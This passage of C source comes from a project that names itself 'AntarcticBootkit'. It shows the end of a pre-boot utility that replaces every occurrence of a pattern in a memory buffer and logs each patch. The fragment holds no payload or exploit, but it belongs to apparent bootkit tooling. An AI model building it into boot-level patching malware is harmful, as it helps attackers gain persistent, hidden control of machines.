		PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Utils/Pattern.c] (ReplaceAllOccurrencesOfString) - Replaced occurrence #%u at %p (offset from base: 0x%lx)\r\n", (UINT32)PatchCount, Found, (UINT64)((UINT8*)Found - Buffer));

		// Advance one byte past the start of this match
		UINT64 Consumed = (UINT64)((UINT8*)Found - SearchBase) + 1;
		SearchBase += Consumed;
		Remaining -= Consumed;
	}


	// ---------------------------------------------------------------------------------------------------------------------
	// Log total replaced occurrences
	PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Utils/Pattern.c] (ReplaceAllOccurrencesOfString) - Total occurrences replaced: %u\r\n", (UINT32)PatchCount);


	// ---------------------------------------------------------------------------------------------------------------------
	// Bye
	PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Utils/Pattern.c] (ReplaceAllOccurrencesOfString) - Bye\r\n");


	// ---------------------------------------------------------------------------------------------------------------------
	// Return
	return PatchCount;
}



// --------------------------------------------------------------------------------------------------------------------------------------------
// --------------------------------------------------------------------------------------------------------------------------------------------
